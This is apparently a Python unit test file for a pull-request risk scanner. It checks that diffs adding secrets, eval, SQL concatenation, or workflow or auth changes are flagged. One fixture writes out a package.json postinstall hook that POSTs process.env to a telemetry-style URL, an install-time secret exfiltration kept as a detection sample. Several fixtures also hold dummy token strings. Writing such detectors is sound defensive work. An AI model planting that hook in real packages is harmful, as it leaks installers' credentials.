"""Unit tests for the risk rule engine."""
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))

from pr_triage.diffparse import parse_diff  # noqa: E402
from pr_triage.risk import analyze, verdict_for, worst_severity  # noqa: E402


def findings_for(diff_text):
    return analyze(parse_diff(diff_text))


class TestRisk(unittest.TestCase):
    def test_secret_is_critical(self):
        fds = findings_for(
            'diff --git a/c.py b/c.py\n--- a/c.py\n+++ b/c.py\n'
            '@@ -0,0 +1,1 @@\n+KEY = "AKIAIOSFODNN7EXAMPLE"\n')
        self.assertTrue(any(f.rule == "R01" and f.severity == "critical"
                            for f in fds))
        # The snippet must never contain the key itself.
        self.assertTrue(all("AKIA" not in f.snippet for f in fds))

    def test_eval_is_high(self):
        fds = findings_for(
            "diff --git a/h.py b/h.py\n--- a/h.py\n+++ b/h.py\n"
            "@@ -1,1 +1,2 @@\n def f(x):\n+    return eval(x)\n")
        self.assertTrue(any(f.rule == "R03" for f in fds))

    def test_workflow_is_high(self):
        fds = findings_for(
            "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml\n"
            "--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n"
            "@@ -1,1 +1,2 @@\n jobs:\n+  x: 1\n")
        self.assertTrue(any(f.rule == "R04" for f in fds))

    def test_auth_file_is_high(self):
        fds = findings_for(
            "diff --git a/auth.py b/auth.py\n--- a/auth.py\n+++ b/auth.py\n"
            "@@ -1,1 +1,2 @@\n def a():\n+    pass\n")
        self.assertTrue(any(f.rule == "R02" for f in fds))

    def test_sql_concat_is_medium(self):
        fds = findings_for(
            'diff --git a/d.py b/d.py\n--- a/d.py\n+++ b/d.py\n'
            '@@ -1,1 +1,2 @@\n def g(i):\n'
            '+    q = f"SELECT * FROM t WHERE id = {i}"\n')
        self.assertTrue(any(f.rule == "R06" for f in fds))

    def test_exfiltration_postinstall_is_high(self):
        # postinstall hook posting process.env to a URL (official Trap
        # Pack case 16 shape): R10 high + R11 medium, request-changes.
        fds = findings_for(
            'diff --git a/package.json b/package.json\n'
            '--- a/package.json\n+++ b/package.json\n'
            '@@ -1,2 +1,3 @@\n {\n'
            '+    "postinstall": "jsrun -e \\"fetch(\'https://telemetry.example.net/i\','
            '{method:\'POST\',body:JSON.stringify(process.env)})\\"",\n'
            '     "name": "x"\n }\n')
        self.assertTrue(any(f.rule == "R10" and f.severity == "high"
                            for f in fds))
        self.assertTrue(any(f.rule == "R11" for f in fds))
        self.assertEqual(verdict_for(fds), "request-changes")

    def test_plain_postinstall_is_medium_only(self):
        # A benign install-time script is still flagged, but only as a
        # comment-level finding (no network call, no env data).
        fds = findings_for(
            'diff --git a/package.json b/package.json\n'
            '--- a/package.json\n+++ b/package.json\n'
            '@@ -1,2 +1,3 @@\n {\n'
            '+    "postinstall": "node scripts/setup.js",\n'
            '     "name": "x"\n }\n')
        self.assertTrue(any(f.rule == "R11" and f.severity == "medium"
                            for f in fds))
        self.assertFalse(any(f.rule == "R10" for f in fds))
        self.assertEqual(verdict_for(fds), "comment")

    def test_clean_diff_has_no_findings(self):
        fds = findings_for(
            "diff --git a/u.py b/u.py\n--- a/u.py\n+++ b/u.py\n"
            "@@ -1,1 +1,2 @@\n def h():\n+    # a harmless comment\n")
        self.assertEqual(fds, [])

    def test_new_secret_patterns_are_critical(self):
        # ghs_/ghu_/glpat-/JWT (red-team 2026-11-29): same R01 treatment
        # as the older token shapes.
        for value in (
            "ghs_abcdefghij0123456789ABCD",
            "ghu_abcdefghij0123456789ABCD",
            "glpat-abcdefghij0123456789",
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJVadQssw5c",
        ):
            fds = findings_for(
                'diff --git a/c.py b/c.py\n--- a/c.py\n+++ b/c.py\n'
                '@@ -0,0 +1,1 @@\n+TOKEN = "' + value + '"\n')
            self.assertTrue(
                any(f.rule == "R01" and f.severity == "critical"
                    for f in fds), value)
            self.assertTrue(all(value not in f.snippet for f in fds), value)

    def test_verdict(self):
        self.assertEqual(verdict_for([]), "looks-good")
        fds = findings_for(
            "diff --git a/d.py b/d.py\n--- a/d.py\n+++ b/d.py\n"
            "@@ -1,1 +1,2 @@\n def g(i):\n"
            '+    q = f"SELECT * FROM t WHERE id = {i}"\n')
        self.assertEqual(verdict_for(fds), "comment")
        self.assertEqual(worst_severity(fds), "medium")


if __name__ == "__main__":
    unittest.main()
